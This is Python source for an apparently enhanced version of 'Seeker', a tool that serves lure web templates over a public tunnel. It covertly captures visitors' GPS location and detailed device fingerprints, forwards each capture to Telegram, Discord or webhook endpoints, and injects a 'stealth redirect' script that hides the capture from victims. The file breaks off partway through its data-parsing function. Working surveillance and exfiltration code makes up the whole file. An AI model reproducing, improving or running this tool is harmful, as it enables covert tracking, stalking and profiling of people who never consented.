#!/usr/bin/env python3

VERSION = '3.1.0'

import sys
import utils
import argparse
import requests
import traceback
import shutil
import threading
import glob
import re
import subprocess as subp
import socket
import importlib
from csv import writer, reader
from datetime import datetime
from time import sleep
from os import path, kill, mkdir, getenv, environ, remove, devnull, listdir
from json import loads, dumps, decoder
from ipaddress import ip_address
from packaging import version
from signal import SIGTERM

# ── rich (optional — graceful fallback to plain ANSI if missing) ──
try:
    from rich.console import Console
    from rich.table import Table
    from rich.live import Live
    from rich.panel import Panel
    from rich.text import Text
    from rich import box
    _RICH = True
except ImportError:
    _RICH = False

R = '\033[31m'; G = '\033[32m'; C = '\033[36m'
W = '\033[0m';  Y = '\033[33m'; M = '\033[35m'

with open(devnull, 'w') as nf:
    sys.stderr = nf
    import psutil
sys.stderr = sys.__stderr__

# ─────────────────────────── CLI args ───────────────────────────────

parser = argparse.ArgumentParser(description=f'Seeker v{VERSION} — Enhanced OSINT Location Tool')
parser.add_argument('-k',   '--kml',       help='KML filename')
parser.add_argument('-p',   '--port',      type=int, default=8080, help='Web server port [ Default : 8080 ]')
parser.add_argument('-u',   '--update',    action='store_true',    help='Check for updates')
parser.add_argument('-v',   '--version',   action='store_true',    help='Prints version')
parser.add_argument('-t',   '--template',  type=int,               help='Load template index (skips interactive prompt)')
parser.add_argument('-d',   '--debugHTTP', type=bool, default=False, help='Disable HTTPS redirection for testing only')
parser.add_argument('-tg',  '--telegram',  help='Telegram bot API token [ Format -> token:chatId ]')
parser.add_argument('-dc',  '--discord',   help='Discord webhook URL for instant capture notify')
parser.add_argument('-wh',  '--webhook',   help='Generic webhook URL [ POST method & unauthenticated ]')
parser.add_argument('-r',   '--redirect',  help='Stealth redirect URL after capture')
parser.add_argument('-nr',  '--no-report', action='store_true',    help='Disable per-session HTML report generation')
parser.add_argument('-cf',  '--cloudflare',action='store_true',    help='Auto-launch cloudflared tunnel and display public URL')
parser.add_argument('-nr2', '--no-rich',   action='store_true',    help='Disable rich terminal UI (plain ANSI fallback)')

args         = parser.parse_args()
kml_fname    = args.kml
port         = getenv('PORT')      or args.port
chk_upd      = args.update
print_v      = args.version
telegram     = getenv('TELEGRAM')  or args.telegram
discord_wh   = getenv('DISCORD')   or args.discord
webhook      = getenv('WEBHOOK')   or args.webhook
redirect_url = getenv('REDIRECT')  or args.redirect
no_report    = args.no_report
use_cloudflare = args.cloudflare
use_rich     = _RICH and not args.no_rich

if (getenv('DEBUG_HTTP') and (getenv('DEBUG_HTTP') == '1' or getenv('DEBUG_HTTP').lower() == 'true')) \
        or args.debugHTTP is True:
    environ['DEBUG_HTTP'] = '1'
else:
    environ['DEBUG_HTTP'] = '0'

templateNum = (
    int(getenv('TEMPLATE'))
    if getenv('TEMPLATE') and getenv('TEMPLATE').isnumeric()
    else args.template
)

path_to_script = path.dirname(path.realpath(__file__))

SITE           = ''
LOG_DIR        = f'{path_to_script}/logs'
DB_DIR         = f'{path_to_script}/db'
REPORT_DIR     = f'{DB_DIR}/reports'
LOG_FILE       = f'{LOG_DIR}/php.log'
DATA_FILE      = f'{DB_DIR}/results.csv'
INFO           = f'{LOG_DIR}/info.txt'
RESULT         = f'{LOG_DIR}/result.txt'
TEMPLATES_JSON = f'{path_to_script}/template/templates.json'
TEMP_KML       = f'{path_to_script}/template/sample.kml'
META_FILE      = f'{path_to_script}/metadata.json'
META_URL       = 'https://raw.githubusercontent.com/thewhiteh4t/seeker/master/metadata.json'
PID_FILE       = f'{path_to_script}/pid'

CSV_HEADERS = [
    'session_id', 'capture_time',
    'os', 'platform', 'device_brand', 'device_model',
    'cpu_cores', 'ram',
    'gpu_vendor', 'gpu_renderer', 'resolution', 'screen_avail',
    'browser', 'browser_version', 'user_agent',
    'language', 'languages', 'accept_lang', 'sec_ch_ua',
    'dnt', 'cookies',
    'color_depth', 'orientation', 'pixel_ratio',
    'max_touch', 'touch_event',
    'tz_name', 'tz_offset',
    'conn_type', 'downlink', 'rtt',
    'bat_level', 'bat_charging',
    'canvas_fp', 'audio_fp',
    'dev_tools', 'color_gamut', 'hdr', 'dark_mode', 'pdf_viewer',
    'public_ip', 'local_ip', 'cf_country', 'referer',
    'continent', 'country', 'region', 'city', 'org', 'isp',
    'latitude', 'longitude', 'accuracy', 'altitude', 'direction', 'speed',
    'gmaps_url'
]

for d in [LOG_DIR, DB_DIR, REPORT_DIR]:
    if not path.isdir(d):
        mkdir(d)

_processed_sessions = set()
_watcher_active     = True
_session_lock       = threading.Lock()

# Live capture table (rich)
_live_table_rows = []   # list of dicts written by data_parser
_live_table_lock = threading.Lock()

# ─────────────────────────── rich console ───────────────────────────

if use_rich:
    console = Console()

def rprint(msg):
    if use_rich:
        console.print(msg)
    else:
        utils.print(msg)


# ───────────────────────────── update check ─────────────────────────

def chk_update():
    try:
        rprint(f'{G}> Fetching Metadata...{W}')
        rqst = requests.get(META_URL, timeout=5)
        if rqst.status_code == 200:
            gh_version = loads(rqst.text)['version']
            if version.parse(gh_version) > version.parse(VERSION):
                rprint(f'{G}> New Update Available : {gh_version}{W}')
            else:
                rprint(f'{G}> Already up to date.{W}')
    except Exception as exc:
        rprint(f'{R}Exception : {str(exc)}{W}')

if chk_upd:
    chk_update()
    sys.exit()

if print_v:
    rprint(VERSION)
    sys.exit()


# ──────────────────────────── banner ────────────────────────────────

def banner():
    with open(META_FILE, 'r') as metadata:
        json_data   = loads(metadata.read())
        twitter_url = json_data['twitter']
        comms_url   = json_data['comms']

    art = r"""
                        __
  ______  ____   ____  |  | __  ____ _______
 /  ___/_/ __ \_/ __ \ |  |/ /_/ __ \\_  __ \
 \___ \ \  ___/\  ___/ |    < \  ___/ |  | \/
/____  > \___  >\___  >|__|_ \ \___  >|__|
     \/      \/     \/      \/     \/"""

    if use_rich:
        console.print(f'[green]{art}[/green]\n')
        console.print(f'[green]\[>][/green] [cyan]Created By   :[/cyan] thewhiteh4t')
        console.print(f'[green] |---> [/green][cyan]Twitter   :[/cyan] {twitter_url}')
        console.print(f'[green] |---> [/green][cyan]Community :[/cyan] {comms_url}')
        console.print(f'[green]\[>][/green] [cyan]Version      :[/cyan] {VERSION}  [yellow](v3.1 Enhanced)[/yellow]\n')
        if redirect_url:
            console.print(f'[green]\[>][/green] [cyan]Stealth Redirect :[/cyan] {redirect_url}\n')
    else:
        utils.print(f'{G}{art}{W}\n')
        utils.print(f'{G}[>] {C}Created By   : {W}thewhiteh4t')
        utils.print(f'{G} |---> {C}Twitter   : {W}{twitter_url}')
        utils.print(f'{G} |---> {C}Community : {W}{comms_url}')
        utils.print(f'{G}[>] {C}Version      : {W}{VERSION}  {Y}(v3.1 Enhanced){W}\n')
        if redirect_url:
            utils.print(f'{G}[>] {C}Stealth Redirect : {W}{redirect_url}\n')


# ──────────────────────── cloudflared tunnel ────────────────────────

_tunnel_proc   = None
_tunnel_url    = None

def start_cloudflare_tunnel(local_port):
    """
    Launch cloudflared in background, parse the .trycloudflare.com URL
    from its stderr stream, print it prominently, return the URL.
    Requires cloudflared to be in PATH; silently skips if not found.
    """
    global _tunnel_proc, _tunnel_url
    if not shutil.which('cloudflared'):
        rprint(f'{Y}[!] cloudflared not found in PATH — tunnel skipped.{W}')
        rprint(f'{Y}    Install: https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/{W}')
        return None

    rprint(f'{G}[+] {C}Launching cloudflared tunnel on port {local_port}...{W}')
    try:
        proc = subp.Popen(
            ['cloudflared', 'tunnel', '--url', f'http://localhost:{local_port}'],
            stdout=subp.PIPE, stderr=subp.STDOUT,
            text=True
        )
        _tunnel_proc = proc
        url = None
        deadline = datetime.now().timestamp() + 15  # wait up to 15s
        for line in proc.stdout:
            if datetime.now().timestamp() > deadline:
                break
            m = re.search(r'https://[a-z0-9\-]+\.trycloudflare\.com', line)
            if m:
                url = m.group(0)
                break
        if url:
            _tunnel_url = url
            if use_rich:
                console.print(Panel(
                    f'[bold green]{url}[/bold green]',
                    title='[bold cyan]Public Tunnel URL[/bold cyan]',
                    border_style='green'
                ))
            else:
                rprint(f'\n{G}╔══════════════════════════════════════╗{W}')
                rprint(f'{G}  PUBLIC TUNNEL URL:{W}')
                rprint(f'{G}  {Y}{url}{W}')
                rprint(f'{G}╚══════════════════════════════════════╝{W}\n')
            # Keep reading stdout in a daemon thread so the buffer doesn't block
            threading.Thread(target=lambda: [proc.stdout.readline() for _ in iter(int, 1)],
                             daemon=True).start()
            return url
        else:
            rprint(f'{R}[-] {C}cloudflared started but no URL found in time.{W}')
            return None
    except Exception as e:
        rprint(f'{R}[-] {C}cloudflared error: {str(e)}{W}')
        return None


# ─────────────────────────── notify ─────────────────────────────────

def send_webhook(content, msg_type):
    if webhook is None:
        return
    if not webhook.lower().startswith(('http://', 'https://')):
        rprint(f'{R}[-] {C}Protocol missing in webhook URL{W}')
        return
    try:
        if 'discord.com/api/webhooks' in webhook.lower():
            from discord_webhook import discord_sender
            discord_sender(webhook, msg_type, content)
        else:
            requests.post(webhook, json=content, timeout=10)
    except Exception as e:
        rprint(f'{R}[-] {C}Webhook error: {str(e)}{W}')


def send_telegram(content, msg_type):
    if telegram is None:
        return
    tmpsplit = telegram.split(':')
    if len(tmpsplit) < 3:
        rprint(f'{R}[-] {C}Telegram token invalid — format: token:chatId{W}')
        return
    from telegram_api import tgram_sender
    tgram_sender(msg_type, content, tmpsplit)


def send_discord_capture(capture_dict):
    """
    Push a formatted Discord embed the moment GPS is captured.
    capture_dict keys: session_id, ip, device, browser, lat, lon,
                       acc, country, city, gmaps_url, timestamp
    """
    if not discord_wh:
        return
    lat = capture_dict.get('lat', 'N/A')
    lon = capture_dict.get('lon', 'N/A')
    acc = capture_dict.get('acc', 'N/A')
    embed = {
        "embeds": [{
            "title": "🎯 Seeker — GPS Captured",
            "color": 0x00e5ff,
            "fields": [
                {"name": "Session",   "value": f"`{capture_dict.get('session_id','N/A')}`",   "inline": False},
                {"name": "Device",    "value": capture_dict.get('device', 'N/A'),              "inline": True},
                {"name": "Browser",   "value": capture_dict.get('browser', 'N/A'),             "inline": True},
                {"name": "Public IP", "value": capture_dict.get('ip', 'N/A'),                  "inline": True},
                {"name": "Country",   "value": capture_dict.get('country', 'N/A'),             "inline": True},
                {"name": "City",      "value": capture_dict.get('city', 'N/A'),                "inline": True},
                {"name": "Accuracy",  "value": acc,                                            "inline": True},
                {"name": "Latitude",  "value": lat,                                            "inline": True},
                {"name": "Longitude", "value": lon,                                            "inline": True},
                {"name": "Maps",      "value": capture_dict.get('gmaps_url', 'N/A'),           "inline": False},
            ],
            "footer": {"text": f"Seeker v{VERSION} · {capture_dict.get('timestamp','N/A')}"}
        }]
    }
    try:
        requests.post(discord_wh, json=embed, timeout=10)
    except Exception as e:
        rprint(f'{R}[-] {C}Discord notify error: {str(e)}{W}')


def send_telegram_capture(capture_dict):
    """Push a tidy Telegram message the moment GPS lands."""
    if not telegram:
        return
    lat   = capture_dict.get('lat', 'N/A')
    lon   = capture_dict.get('lon', 'N/A')
    acc   = capture_dict.get('acc', 'N/A')
    gmaps = capture_dict.get('gmaps_url', 'N/A')
    msg   = (
        f"🎯 *Seeker GPS Captured*\n\n"
        f"📱 *Device:* `{capture_dict.get('device','N/A')}`\n"
        f"🌐 *IP:* `{capture_dict.get('ip','N/A')}`\n"
        f"🏙 *Location:* {capture_dict.get('city','N/A')}, {capture_dict.get('country','N/A')}\n"
        f"📍 *Lat:* `{lat}`\n"
        f"📍 *Lon:* `{lon}`\n"
        f"🎯 *Accuracy:* `{acc}`\n"
        f"🗺 [Open Maps]({gmaps})"
    )
    try:
        parts   = telegram.split(':')
        bot_tok = parts[0] + ':' + parts[1]
        chat_id = parts[2]
        requests.post(
            f'https://api.telegram.org/bot{bot_tok}/sendMessage',
            json={'chat_id': chat_id, 'text': msg, 'parse_mode': 'Markdown'},
            timeout=10
        )
    except Exception as e:
        rprint(f'{R}[-] {C}Telegram GPS notify error: {str(e)}{W}')


# ─────────────────────── UA device parser ───────────────────────────

_UA_BRANDS = [
    (r'(?i)(iPhone)',                              'Apple',   r'iPhone'),
    (r'(?i)(iPad)',                                'Apple',   r'iPad'),
    (r'(?i)SM-([A-Z]\d+\w*)',                     'Samsung', r'Galaxy SM-\1'),
    (r'(?i)(SAMSUNG[- ])([\w ]+)',                'Samsung', r'\2'),
    (r'(?i)(Redmi[\w ]+)',                        'Xiaomi',  r'\1'),
    (r'(?i)(POCO[\w ]+)',                         'Xiaomi',  r'\1'),
    (r'(?i)Mi\s+([\w]+)',                         'Xiaomi',  r'Mi \1'),
    (r'(?i)(Pixel\s*\d+\w*)',                     'Google',  r'\1'),
    (r'(?i)(Nexus\s*[\w]+)',                      'Google',  r'\1'),
    (r'(?i)(OnePlus[\w ]+)',                      'OnePlus', r'\1'),
    (r'(?i)(ONEPLUS[\w ]+)',                      'OnePlus', r'\1'),
    (r'(?i)(CPH[\d]+)',                           'OPPO',    r'OPPO \1'),
    (r'(?i)(RMX[\d]+)',                           'Realme',  r'Realme \1'),
    (r'(?i)(VOG|ELE|CLT|STF|ANA|NOH)-[A-Z0-9]+','Huawei',  r'Huawei'),
    (r'(?i)(Moto[\w ]+)',                         'Motorola',r'\1'),
    (r'(?i)ASUS[_ ]([\w]+)',                      'ASUS',    r'ASUS \1'),
    (r'(?i)(LM-[A-Z0-9]+)',                       'LG',      r'LG \1'),
    (r'(?i)(Windows NT)',                         'Windows', r'Desktop'),
    (r'(?i)(Macintosh)',                          'Apple',   r'Mac'),
    (r'(?i)(X11)',                                'Linux',   r'Desktop'),
]

_UA_BROWSERS = [
    (r'(?i)Edg/([\d.]+)',           'Edge',           r'\1'),
    (r'(?i)OPR/([\d.]+)',           'Opera',          r'\1'),
    (r'(?i)SamsungBrowser/([\d.]+)','Samsung Browser',r'\1'),
    (r'(?i)UCBrowser/([\d.]+)',     'UC Browser',     r'\1'),
    (r'(?i)YaBrowser/([\d.]+)',     'Yandex',         r'\1'),
    (r'(?i)Firefox/([\d.]+)',       'Firefox',        r'\1'),
    (r'(?i)Chrome/([\d.]+)',        'Chrome',         r'\1'),
    (r'(?i)Safari/([\d.]+)',        'Safari',         r'\1'),
]

def parse_ua(ua_string):
    brand = 'Unknown'; model = 'Unknown'; brw = 'Unknown'; brw_v = 'Unknown'
    for pattern, b, m_tmpl in _UA_BRANDS:
        m = re.search(pattern, ua_string)
        if m:
            brand = b
            try:    model = re.sub(pattern, m_tmpl, m.group(0)).strip()
            except: model = b
            break
    for pattern, b_name, v_tmpl in _UA_BROWSERS:
        m = re.search(pattern, ua_string)
        if m:
            brw   = b_name
            brw_v = m.group(1) if m.lastindex else 'N/A'
            break
    return brand, model, brw, brw_v


# ─────────────────────── IP recon chain ─────────────────────────────

IP_PROVIDERS = [
    {'name':'ipwhois.app', 'url':'https://ipwhois.app/json/{ip}',
     'map':{'continent':'continent','country':'country','region':'region','city':'city','org':'org','isp':'isp'}},
    {'name':'ip-api.com',  'url':'http://ip-api.com/json/{ip}',
     'map':{'continent':'continent','country':'country','region':'regionName','city':'city','org':'org','isp':'isp'}},
    {'name':'ipinfo.io',   'url':'https://ipinfo.io/{ip}/json',
     'map':{'continent':'','country':'country','region':'region','city':'city','org':'org','isp':'org'}},
]

def ip_recon(var_ip):
    for prov in IP_PROVIDERS:
        try:
            rprint(f'{G}[+] {C}IP recon via {Y}{prov["name"]}{C}...{W}', end='')
            rqst = requests.get(prov['url'].format(ip=var_ip), timeout=6)
            if rqst.status_code == 200:
                data   = loads(rqst.text)
                result = {f: str(data.get(k,'N/A')) if k else 'N/A' for f,k in prov['map'].items()}
                rprint(f'{C}[ {G}✔{C} ]{W}')
                return result, data
        except Exception as e:
            rprint(f'{C}[ {R}✘ {str(e)[:28]}{C} ]{W}')
    return None, {}


# ──────────────────── rich live capture table ────────────────────────

def _build_rich_table():
    t = Table(
        box=box.SIMPLE_HEAVY,
        border_style='cyan',
        header_style='bold cyan',
        show_lines=True,
        expand=True,
        title=f'[bold green]Seeker v{VERSION} — Live Captures[/bold green]'
    )
    t.add_column('#',          style='dim',         width=3)
    t.add_column('Session',    style='yellow',      width=12)
    t.add_column('Time',       style='white',       width=19)
    t.add_column('Device',     style='magenta',     width=22)
    t.add_column('Browser',    style='cyan',        width=16)
    t.add_column('Public IP',  style='green',       width=15)
    t.add_column('Country',    style='white',       width=10)
    t.add_column('City',       style='white',       width=14)
    t.add_column('GPS',        style='bold green',  width=10)
    t.add_column('Accuracy',   style='dim',         width=10)
    t.add_column('DevTools',   style='red',         width=10)
    t.add_column('Audio FP',   style='dim',         width=14)

    with _live_table_lock:
        rows = list(_live_table_rows)
    for i, r in enumerate(rows, 1):
        gps_status = '[green]✔ YES[/green]' if r.get('has_gps') else '[red]✘ NO[/red]'
        dt_val     = r.get('dev_tools','N/A')
        dt_colored = f'[red]{dt_val}[/red]' if dt_val == 'Detected' else f'[green]{dt_val}[/green]'
        t.add_row(
            str(i),
            r.get('session_id','')[:10],
            r.get('timestamp','N/A'),
            f"{r.get('brand','?')} {r.get('model','')}".strip()[:22],
            f"{r.get('browser','?')} {r.get('brw_ver','')}".strip()[:16],
            r.get('ip','N/A'),
            r.get('country','N/A'),
            r.get('city','N/A'),
            gps_status,
            r.get('accuracy','N/A'),
            dt_colored,
            r.get('audio_fp','N/A')[:14],
        )
    return t


# ──────────────────────── HTML report ───────────────────────────────

def generate_report(session_id, info_json, result_json, ip_data, gmaps_url):
    if no_report:
        return

    ts     = info_json.get('timestamp', datetime.now().strftime('%Y-%m-%d %H:%M:%S'))
    var_ip = info_json.get('ip', 'N/A')
    lat    = result_json.get('lat', 'N/A')
    lon    = result_json.get('lon', 'N/A')
    acc    = result_json.get('acc', 'N/A')
    gmaps  = gmaps_url if gmaps_url else '#'
    lat_c  = lat.replace(' deg','').strip()
    lon_c  = lon.replace(' deg','').strip()

    def row(label, value, highlight=False):
        cls = ' class="hi"' if highlight else ''
        return f'<tr{cls}><td>{label}</td><td>{value}</td></tr>'

    device_rows = ''.join([
        row('OS',            info_json.get('os','N/A')),
        row('Platform',      info_json.get('platform','N/A')),
        row('Device Brand',  info_json.get('device_brand','N/A'), True),
        row('Device Model',  info_json.get('device_model','N/A'), True),
        row('Browser',       info_json.get('browser','N/A') + ' ' + info_json.get('browser_version','')),
        row('CPU Cores',     info_json.get('cores','N/A')),
        row('RAM',           str(info_json.get('ram','N/A')) + ' GB'),
        row('GPU',           info_json.get('render','N/A')),
        row('Resolution',    str(info_json.get('wd','?')) + 'x' + str(info_json.get('ht','?'))),
        row('Screen Avail',  info_json.get('screen_avail','N/A')),
        row('Color Depth',   info_json.get('color_depth','N/A')),
        row('Pixel Ratio',   str(info_json.get('pixel_ratio','N/A'))),
        row('Orientation',   info_json.get('orientation','N/A')),
        row('Touch Points',  str(info_json.get('max_touch','N/A'))),
        row('Battery',       info_json.get('bat_level','N/A') + ' | Charging: ' + info_json.get('bat_charging','N/A')),
        row('Language',      info_json.get('language','N/A')),
        row('Accept-Language', info_json.get('accept_lang','N/A')),
        row('Timezone',      info_json.get('tz_name','N/A') + ' (' + info_json.get('tz_offset','N/A') + ')'),
        row('Connection',    info_json.get('conn_type','N/A') + ' | DL: ' + info_json.get('downlink','N/A') + ' RTT: ' + info_json.get('rtt','N/A')),
        row('Color Gamut',   info_json.get('color_gamut','N/A')),
        row('HDR',           info_json.get('hdr','N/A')),
        row('Dark Mode',     info_json.get('dark_mode','N/A')),
        row('PDF Viewer',    info_json.get('pdf_viewer','N/A')),
        row('DNT',           info_json.get('dnt','N/A')),
        row('Canvas FP',     info_json.get('canvas_fp','N/A')),
        row('Audio FP',      info_json.get('audio_fp','N/A'), True),
        row('DevTools',      info_json.get('dev_tools','N/A'), True),
        row('Sec-CH-UA',     info_json.get('sec_ch_ua','N/A')),
        row('User Agent',    f'<span style="font-size:11px;word-break:break-all;">{info_json.get("user_agent","N/A")}</span>'),
    ])

    net_rows = ''.join([
        row('Public IP',   var_ip, True),
        row('Local IP',    info_json.get('local_ip','N/A'), True),
        row('CF Country',  info_json.get('cf_country','N/A')),
        row('Referer',     info_json.get('referer','N/A')),
        row('Continent',   ip_data.get('continent','N/A')),
        row('Country',     ip_data.get('country','N/A')),
        row('Region',      ip_data.get('region','N/A')),
        row('City',        ip_data.get('city','N/A')),
        row('ISP',         ip_data.get('isp','N/A')),
        row('Org',         ip_data.get('org','N/A')),
    ])

    # Raw headers table
    raw_h = info_json.get('raw_headers', {})
    raw_rows = ''.join(row(k, v) for k, v in raw_h.items()) if raw_h else row('N/A', '')

    loc_status = result_json.get('status','N/A')
    if loc_status == 'success':
        map_iframe = f'''
        <div class="map-wrap">
          <iframe src="https://maps.google.com/maps?q={lat_c},{lon_c}&z=14&output=embed"
            allowfullscreen loading="lazy" referrerpolicy="no-referrer"
            style="width:100%;height:280px;border:0;border-radius:8px;"></iframe>
          <div style="margin-top:8px;text-align:center;">
            <a href="{gmaps}" target="_blank" class="btn">Open in Google Maps</a>
          </div>
        </div>'''
        loc_rows = ''.join([
            row('Status',   '✅ SUCCESS', True),
            row('Latitude', lat),
            row('Longitude',lon),
            row('Accuracy', acc),
            row('Altitude', result_json.get('alt','N/A')),
            row('Direction',result_json.get('dir','N/A')),
            row('Speed',    result_json.get('spd','N/A')),
        ])
    else:
        map_iframe = ''
        loc_rows   = row('Status','❌ ' + result_json.get('error','Denied/Unavailable'), True)

    html = f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Seeker Report — {session_id}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{background:#0d0d14;color:#c8d0e0;font-family:'Segoe UI',system-ui,sans-serif;padding:20px;}}
h1{{font-size:20px;font-weight:700;color:#fff;margin-bottom:4px;}}
.meta{{font-size:12px;color:#555;margin-bottom:24px;}} .meta span{{color:#ff6b00;}}
.card{{background:#13131e;border:1px solid #1e1e30;border-radius:10px;padding:18px;margin-bottom:16px;}}
.card h2{{font-size:13px;letter-spacing:2px;color:#ff6b00;font-weight:700;text-transform:uppercase;margin-bottom:14px;border-bottom:1px solid #1e1e30;padding-bottom:8px;}}
table{{width:100%;border-collapse:collapse;font-size:13px;}}
td{{padding:7px 10px;border-bottom:1px solid #1a1a28;vertical-align:top;}}
td:first-child{{color:#666;width:38%;white-space:nowrap;}}
td:last-child{{color:#c8d0e0;}}
tr.hi td:last-child{{color:#00e5ff;font-weight:600;}}
.btn{{display:inline-block;padding:8px 20px;background:#ff6b00;color:#fff;border-radius:6px;text-decoration:none;font-size:13px;font-weight:600;}}
.map-wrap{{margin-top:14px;}}
.sid{{font-family:monospace;font-size:11px;color:#444;}}
</style>
</head>
<body>
<h1>🎯 Seeker Capture Report</h1>
<div class="meta">Session <span>{session_id}</span> &nbsp;·&nbsp; Captured {ts}</div>
<div class="card"><h2>📱 Device Fingerprint</h2><table>{device_rows}</table></div>
<div class="card"><h2>🌐 Network &amp; IP</h2><table>{net_rows}</table></div>
<div class="card"><h2>🔧 Raw HTTP Headers</h2><table>{raw_rows}</table></div>
<div class="card"><h2>📍 GPS Location</h2><table>{loc_rows}</table>{map_iframe}</div>
<div class="sid">Report saved: db/reports/{session_id}.html</div>
</body>
</html>'''

    rpath = f'{REPORT_DIR}/{session_id}.html'
    with open(rpath, 'w') as rf:
        rf.write(html)
    rprint(f'{G}[+] {C}Report saved : {W}{rpath}')


# ──────────────────────── template select ───────────────────────────

def template_select(site):
    rprint(f'{Y}[!] Select a Template :{W}\n')
    with open(TEMPLATES_JSON, 'r') as templ:
        templ_json = loads(templ.read())

    for item in templ_json['templates']:
        rprint(f'{G}[{templ_json["templates"].index(item)}] {C}{item["name"]}{W}')

    try:
        selected = -1
        if templateNum is not None:
            if 0 <= templateNum < len(templ_json['templates']):
                selected = templateNum
        else:
            selected = int(input(f'{G}[>] {W}'))
        if selected < 0:
            rprint(f'{R}[-] {C}Invalid Input!{W}')
            sys.exit()
    except ValueError:
        rprint(f'{R}[-] {C}Invalid Input!{W}')
        sys.exit()

    try:
        tmpl = templ_json['templates'][selected]
        site = tmpl['dir_name']
    except IndexError:
        rprint(f'{R}[-] {C}Invalid Input!{W}')
        sys.exit()

    print()
    rprint(f'{G}[+] {C}Loading {Y}{tmpl["name"]} {C}Template...{W}')
    importlib.import_module(f'template.{tmpl["import_file"]}')

    for php in ['error.php', 'info.php', 'result.php']:
        handler = php.replace('.php', '_handler.php')
        shutil.copyfile(f'php/{php}', f'template/{site}/{handler}')

    jsdir = f'template/{site}/js'
    if not path.isdir(jsdir):
        mkdir(jsdir)
    shutil.copyfile('js/location.js', f'{jsdir}/location.js')

    if redirect_url:
        inject_redirect(f'{jsdir}/location.js')

    return site


def inject_redirect(js_path):
    with open(js_path, 'r') as f:
        src = f.read()
    redirect_code = f'''
// ── Stealth redirect injected by seeker ──
(function() {{
  var _orig_locate = locate;
  locate = function(cb, ecb) {{
    _orig_locate(function() {{
      if (cb) cb();
      setTimeout(function() {{ window.location.replace("{redirect_url}"); }}, 800);
    }}, function(e, t) {{
      if (ecb) ecb(e, t);
      setTimeout(function() {{ window.location.replace("{redirect_url}"); }}, 800);
    }});
  }};
}})();
'''
    with open(js_path, 'a') as f:
        f.write(redirect_code)
    rprint(f'{G}[+] {C}Stealth redirect injected → {W}{redirect_url}')


# ───────────────────────────── server ───────────────────────────────

def server():
    print()
    port_free = False
    rprint(f'{G}[+] {C}Port : {W}{port}\n')
    rprint(f'{G}[+] {C}Starting PHP Server...{W}', end='')
    cmd = ['php', '-S', f'0.0.0.0:{port}', '-t', f'template/{SITE}/']

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        try:
            sock.connect(('127.0.0.1', port))
        except ConnectionRefusedError:
            port_free = True

    if not port_free and path.exists(PID_FILE):
        with open(PID_FILE, 'r') as pid_info:
            pid = int(pid_info.read().strip())
        try:
            old_proc = psutil.Process(pid)
            rprint(f'{C}[ {R}✘{C} ]{W}')
            rprint(f'{Y}[!] Old PHP instance found — restarting...{W}')
            rprint(f'{G}[+] {C}Starting PHP Server...{W}', end='')
            sleep(1)
            try:
                if old_proc.status() != 'running':
                    old_proc.kill()
                else:
                    rprint(f'{C}[ {R}✘{C} ]{W}')
                    rprint(f'{R}[-] {C}Cannot kill old PHP — do it manually{W}')
                    sys.exit()
            except psutil.NoSuchProcess:
                pass
        except psutil.NoSuchProcess:
            rprint(f'{C}[ {R}✘{C} ]{W}')
            rprint(f'{R}[-] {C}Port {port} used by another service{W}')
            sys.exit()
    elif not port_free:
        rprint(f'{C}[ {R}✘{C} ]{W}')
        rprint(f'{R}[-] {C}Port {port} used by another service{W}')
        sys.exit()

    with open(LOG_FILE, 'w') as phplog:
        proc = subp.Popen(cmd, stdout=phplog, stderr=phplog)
        with open(PID_FILE, 'w') as pid_out:
            pid_out.write(str(proc.pid))
        sleep(3)
        try:
            if requests.get(f'http://127.0.0.1:{port}/index.html').status_code == 200:
                rprint(f'{C}[ {G}✔{C} ]{W}')
                print()
            else:
                rprint(f'{C}[ {R}✘{C} ]{W}')
                cl_quit()
        except requests.ConnectionError:
            rprint(f'{C}[ {R}✘{C} ]{W}')
            cl_quit()


# ──────────────────── session-aware file watcher ─────────────────────

def file_watcher():
    printed = False
    if use_rich:
        with Live(_build_rich_table(), console=console, refresh_per_second=2, screen=False) as live:
            while _watcher_active:
                _watch_tick(live)
                sleep(0.5)
    else:
        while _watcher_active:
            _watch_tick(None)
            sleep(0.5)


def _watch_tick(live):
    global _watcher_active
    try:
        result_files = glob.glob(f'{LOG_DIR}/result_*.txt')
        for rf in result_files:
            m = re.search(r'result_(.+)\.txt$', rf)
            if not m:
                continue
            sid = m.group(1)
            with _session_lock:
                if sid in _processed_sessions:
                    continue
                if path.getsize(rf) == 0:
                    continue
                info_f = f'{LOG_DIR}/info_{sid}.txt'
                if not path.exists(info_f) or path.getsize(info_f) == 0:
                    continue
                _processed_sessions.add(sid)
            rprint(f'\n{M}[>>] {C}New session captured: {Y}{sid}{W}')
            data_parser(sid, info_f, rf)
            if live:
                live.update(_build_rich_table())

        # Legacy fallback
        if path.exists(RESULT) and path.getsize(RESULT) > 0:
            if path.exists(INFO) and path.getsize(INFO) > 0:
                if not result_files:
                    with _session_lock:
                        if 'legacy' not in _processed_sessions:
                            _processed_sessions.add('legacy')
                            data_parser('legacy', INFO, RESULT)
                            if live:
                                live.update(_build_rich_table())

    except Exception as exc:
        rprint(f'{R}[-] {C}Watcher error: {str(exc)}{W}')


def wait():
    if not use_rich:
        rprint(f'{G}[+] {C}Waiting for client...{Y} [ctrl+c to exit]{W}\n')
    t = threading.Thread(target=file_watcher, daemon=True)
    t.start()
    t.join()


# ─────────────────────────── csv helpers ────────────────────────────

def ensure_csv_headers():
    write_header = True
    if path.exists(DATA_FILE) and path.getsize(DATA_FILE) > 0:
        with open(DATA_FILE, 'r') as f:
            first = next(reader(f), None)
            if first and first[0] == 'session_id':
                write_header = False
    if write_header:
        with open(DATA_FILE, 'a', newline='') as csvfile:
            writer(csvfile).writerow(CSV_HEADERS)


def csvout(row_data):
    ensure_csv_headers()
    with open(DATA_FILE, 'a', newline='') as csvfile:
        writer(csvfile).writerow(row_data)
    rprint(f'{G}[+] {C}CSV saved  : {W}{DATA_FILE}\n')


# ─────────────────────────── data parser ────────────────────────────

def data_parser(session_id, info_path, result_path):
    data_row = []

    try:
        with open(info_path, 'r') as f:
            info_json = loads(f.read())
    except (OSError, decoder.JSONDecodeError) as e:
        rprint(f'{R}[-] {C}Info parse error ({session_id}): {str(e)}{W}')
        return

    capture_time  = info_json.get('timestamp', datetime.now().strftime('%Y-%m-%d %H:%M:%S'))
    var_ua        = info_json.get('user_agent', '')
